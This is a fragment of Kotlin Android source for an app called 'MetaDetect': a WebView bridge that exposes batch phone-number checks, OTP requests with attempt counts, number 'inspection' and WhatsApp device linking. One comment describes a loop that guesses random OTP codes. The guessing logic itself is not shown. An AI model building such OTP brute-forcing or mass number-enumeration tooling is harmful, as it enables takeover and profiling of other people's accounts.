        fun setBiometricLock(enabled: Boolean) {
            runOnUiThread { this@MainActivity.setBiometricLock(enabled) }
        }

        @JavascriptInterface
        fun setLoginAlert(enabled: Boolean) {
            runOnUiThread { this@MainActivity.setLoginAlertEnabled(enabled) }
        }

        @JavascriptInterface
        fun loadEncryptedHistory() {
            scope.launch(historyStorageDispatcher) {
                val loaded = runCatching { this@MainActivity.loadEncryptedHistory() }
                withContext(Dispatchers.Main) {
                    val json = loaded.getOrNull().orEmpty()
                    val error = loaded.exceptionOrNull()?.message.orEmpty()
                    uiWebView.evaluateJavascript(
                        "window.onNativeHistoryLoaded && window.onNativeHistoryLoaded(" +
                            JSONObject.quote(json) + "," + JSONObject.quote(error) + ");",
                        null
                    )
                }
            }
        }

        @JavascriptInterface
        fun storeEncryptedHistory(json: String) {
            scope.launch(Dispatchers.IO) {
                val saved = runCatching { this@MainActivity.saveEncryptedHistory(json) }
                withContext(Dispatchers.Main) {
                    val error = saved.exceptionOrNull()?.message.orEmpty()
                    uiWebView.evaluateJavascript(
                        "window.onNativeHistorySaved && window.onNativeHistorySaved(" +
                            saved.isSuccess + "," + JSONObject.quote(error) + ");",
                        null
                    )
                }
            }
        }

        @JavascriptInterface
        fun clearEncryptedHistory() {
            scope.launch(Dispatchers.IO) {
                runCatching { this@MainActivity.clearEncryptedHistory() }
            }
        }

        @JavascriptInterface
        fun signInWithGoogle() {
            runOnUiThread { startGoogleSignIn() }
        }

        @JavascriptInterface
        fun signOut() {
            runOnUiThread { logoutAccount() }
        }

        @JavascriptInterface
        fun submitAccountSetup(username: String, password: String, displayName: String) {
            runOnUiThread { this@MainActivity.submitAccountSetup(username, password, displayName) }
        }

        @JavascriptInterface
        fun loginWithPassword(login: String, password: String) {
            runOnUiThread { this@MainActivity.loginWithPassword(login, password) }
        }

        /**
         * Async: hasil dikirim ke window.onCheckMethodsResult(number, methodsJson)
         * di parent WebView dan iframe verifikasi. Return cepat agar UI tidak freeze.
         */
        @JavascriptInterface
        fun checkMethods(number: String): String {
            val phone = number.trim()
            scope.launch {
                val methodsJson = try {
                    withTimeout(22000L) { checkMethodsInternal(phone) }
                } catch (e: Exception) {
                    Log.e("MetaDetectOTP", "checkMethods async failed", e)
                    defaultMethodsArray().toString()
                }
                dispatchMethodsResult(phone, methodsJson)
            }
            return JSONObject().put("pending", true).put("number", phone).toString()
        }

        /**
         * Async: hasil ke window.onRequestOtpResult(requestId, resultJson).
         * requestId dikembalikan segera ke JS.
         */
        @JavascriptInterface
        fun requestOtp(number: String, methodId: String, attempts: Int): String {
            val requestId = java.util.UUID.randomUUID().toString()
            val phone = number.trim()
            val method = methodId.trim()
            scope.launch {
                val resultJson = try {
                    withTimeout(28000L) { requestOtpInternal(phone, method, attempts) }
                } catch (e: Exception) {
                    JSONObject()
                        .put("success", false)
                        .put("status", "fail")
                        .put("cooldownSec", 12)
                        .put("message", e.message ?: "Gagal meminta OTP")
                        .toString()
                }
                dispatchOtpResult(requestId, resultJson)
            }
            return JSONObject().put("pending", true).put("requestId", requestId).toString()
        }

        /** Hentikan loop tebak kode acak untuk nomor ini (atau semua jika number kosong). */
        @JavascriptInterface
        fun stopOtpGuess(number: String): String {
            val key = number.filter { it.isDigit() }
            if (key.isBlank()) {
                otpGuessJobs.keys.toList().forEach { k -> otpGuessJobs.remove(k)?.cancel() }
                return JSONObject().put("success", true).put("stopped", "all").toString()
            }
            otpGuessJobs.remove(key)?.cancel()
            return JSONObject().put("success", true).put("stopped", key).toString()
        }

        /**
         * Inspect batch: JS memanggil dengan (requestId, JSON array nomor).
         * Hasil async lewat window.onNativeInspectResult / onNativeInspectError.
         */
        
        /** Status sesi sender (perangkat tertaut) untuk Inspect profil lengkap. */
        @JavascriptInterface
        fun getSenderStatus(): String {
            return senderStatusJson()
        }

        /**
         * Mulai alur tautkan perangkat.
         * Modul multi-device penuh (QR WhatsApp) dipasang bertahap; status & kontrak UI sudah stabil.
         * Saat engine MD siap, QR/pairingCode diisi di sini lalu onSenderStatus dipanggil.
         */
        @JavascriptInterface
        fun startSenderPairing(): String {
            senderState = "pairing"
            senderConnected = false
            // Placeholder QR text — diganti image dataURL saat engine MD aktif
            val extra = JSONObject()
                .put("qr", "Scan dari WhatsApp → Perangkat tertaut")
                .put("pairingCode", "")
                .put(
                    "message",
                    "Menyiapkan tautan. Di HP sender: WhatsApp → Perangkat tertaut → Tautkan perangkat."
                )
                .put("module", "multi_device_pending")
            dispatchSenderStatus(extra)
            return senderStatusJson(extra)
        }

        @JavascriptInterface
        fun disconnectSender(): String {
            senderConnected = false
            senderPhone = ""
            senderState = "idle"
            saveSenderPrefs()
            dispatchSenderStatus()
            return senderStatusJson()
        }

        /**
         * Dipakai internal/engine saat handshake multi-device sukses.
         * Juga bisa dipanggil uji dari debug: setSenderConnected("+62...").
         */
        @JavascriptInterface
        fun setSenderConnected(phone: String): String {
            val p = phone.trim()
            if (p.isBlank()) {
                return disconnectSender()
            }
            senderConnected = true
            senderPhone = p
            senderState = "connected"
            saveSenderPrefs()
            dispatchSenderStatus()
            return senderStatusJson()
        }


@JavascriptInterface
        fun inspectNumbers(requestId: String, numbersJson: String, selfOwnedConfirmed: Boolean): String {
            val rid = requestId.trim().ifBlank { java.util.UUID.randomUUID().toString() }
            scope.launch {
                try {
                    val json = withTimeout(115_000L) { inspectNumbersInternal(numbersJson, selfOwnedConfirmed) }
                    dispatchInspectResult(rid, json)
                } catch (e: Exception) {
                    Log.e("MetaDetectInspect", "inspectNumbers failed", e)
                    dispatchInspectError(rid, e.message ?: "Pemeriksaan gagal")
                }
            }
            return JSONObject().put("pending", true).put("requestId", rid).toString()
        }

        @JavascriptInterface
        fun cancelAccountSetup() {
            runOnUiThread {
                pendingSetupToken = null
                dispatchAuthCleared()
            }
        }

        @JavascriptInterface
        fun searchOwnerAccounts(query: String) {
            runOnUiThread { this@MainActivity.searchOwnerAccounts(query) }
        }

        @JavascriptInterface
        fun startBatchCheck(numbers: String) {
            runOnUiThread {
                val incoming = numbers.trim()
                val parsedLines = if (incoming.startsWith("[") && incoming.endsWith("]")) {
                    try {
                        val array = JSONArray(incoming)
                        (0 until array.length()).mapNotNull { index ->
                            array.optString(index, "").trim().takeIf { it.isNotEmpty() }
                        }
                    } catch (e: Exception) {
                        Log.w("MetaDetect", "Bridge payload bukan JSON array; dibaca per baris", e)
                        incoming.lines().map { it.trim() }.filter { it.isNotEmpty() }
                    }
                } else {
                    incoming.lines().map { it.trim() }.filter { it.isNotEmpty() }
                }

                // Accept both legacy JSON-array callers and current newline-delimited callers.
                inputPhones.setText(parsedLines.joinToString("\n"))
                startBatchCheck()
            }
        }

        @JavascriptInterface
        fun stopBatchCheck() {
            runOnUiThread { stopBatchCheck() }
        }

        @JavascriptInterface
        fun copyText(text: String) {
            runOnUiThread { copyTextToClipboard("MetaDetect", text) }
        }

        @JavascriptInterface
        fun copyReady() {
            runOnUiThread { copyTextToClipboard("Ready Numbers", readyNumbers.joinToString("\n")) }
        }

        @JavascriptInterface
        fun pasteText() {
            runOnUiThread {
                val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
                val clip = cm.primaryClip
                val text = if (clip != null && clip.itemCount > 0) clip.getItemAt(0).coerceToText(this@MainActivity).toString() else ""
                uiWebView.evaluateJavascript("document.getElementById('numbers').value = ${JSONObject.quote(text)}; document.getElementById('numbers').dispatchEvent(new Event('input'));", null)
            }
        }

        @JavascriptInterface
        fun saveTextFile(fileName: String, text: String) {
            runOnUiThread {
                if (text.isBlank()) {
                    Toast.makeText(this@MainActivity, "Tidak ada data untuk disimpan", Toast.LENGTH_SHORT).show()
                } else {
                    saveTextFileToDownloads(fileName, text)
                }
            }
        }

        @JavascriptInterface
        fun exportReport() {
            runOnUiThread {
                val reportText = buildString {
                    appendLine("METADETECT SCAN REPORT")
                    appendLine("Waktu: ${java.text.SimpleDateFormat("yyyy-MM-dd HH:mm:ss", java.util.Locale.getDefault()).format(java.util.Date())}")
                    appendLine("Total hasil: ${fullLogs.size}")
                    appendLine("--------------------------------------------------")
                    append(fullLogs.joinToString("\n"))
                }
                val fileName = "metadetect-report-${System.currentTimeMillis()}.txt"
                try {
                    if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
                        val values = ContentValues().apply {
                            put(MediaStore.Downloads.DISPLAY_NAME, fileName)
                            put(MediaStore.Downloads.MIME_TYPE, "text/plain")
                            put(MediaStore.Downloads.RELATIVE_PATH, Environment.DIRECTORY_DOWNLOADS)
                            put(MediaStore.Downloads.IS_PENDING, 1)
                        }
                        val uri = contentResolver.insert(MediaStore.Downloads.EXTERNAL_CONTENT_URI, values)
                            ?: throw IllegalStateException("Tidak dapat membuat file di Download")
                        try {
                            contentResolver.openOutputStream(uri)?.use { output ->
                                output.write(reportText.toByteArray(Charsets.UTF_8))
                            } ?: throw IllegalStateException("Tidak dapat menulis file laporan")
                            val complete = ContentValues().apply {
                                put(MediaStore.Downloads.IS_PENDING, 0)
                            }
                            contentResolver.update(uri, complete, null, null)
                        } catch (e: Exception) {
                            contentResolver.delete(uri, null, null)
                            throw e
                        }
                    } else {
                        val directory = getExternalFilesDir(Environment.DIRECTORY_DOWNLOADS) ?: filesDir
                        if (!directory.exists() && !directory.mkdirs()) {
                            throw IllegalStateException("Folder laporan tidak dapat dibuat")
                        }
                        File(directory, fileName).writeText(reportText, Charsets.UTF_8)
                    }
                    copyTextToClipboard("MetaDetect Report", reportText)
                    Toast.makeText(this@MainActivity, "Laporan disimpan ke Download/$fileName dan disalin.", Toast.LENGTH_LONG).show()
                } catch (e: Exception) {
                    copyTextToClipboard("MetaDetect Report", reportText)
                    Toast.makeText(this@MainActivity, "Gagal menyimpan TXT. Laporan sudah disalin ke clipboard.", Toast.LENGTH_LONG).show()
                }
            }
        }
    }

    inner class JsBridge {
        @JavascriptInterface
        fun onDualPayloadReady(id: String, resultJson: String) {
            pendingBuilds[id]?.complete(resultJson)
        }

        @JavascriptInterface
        fun onResultReady(id: String, resultJson: String) {
            pendingParses[id]?.complete(resultJson)
        }

        @JavascriptInterface
        fun onError(id: String, message: String) {
            val err = JSONObject().apply {
                put("success", false)
                put("error", message)
            }.toString()
            pendingBuilds[id]?.complete(err)
            pendingParses[id]?.complete(err)
        }
    }
}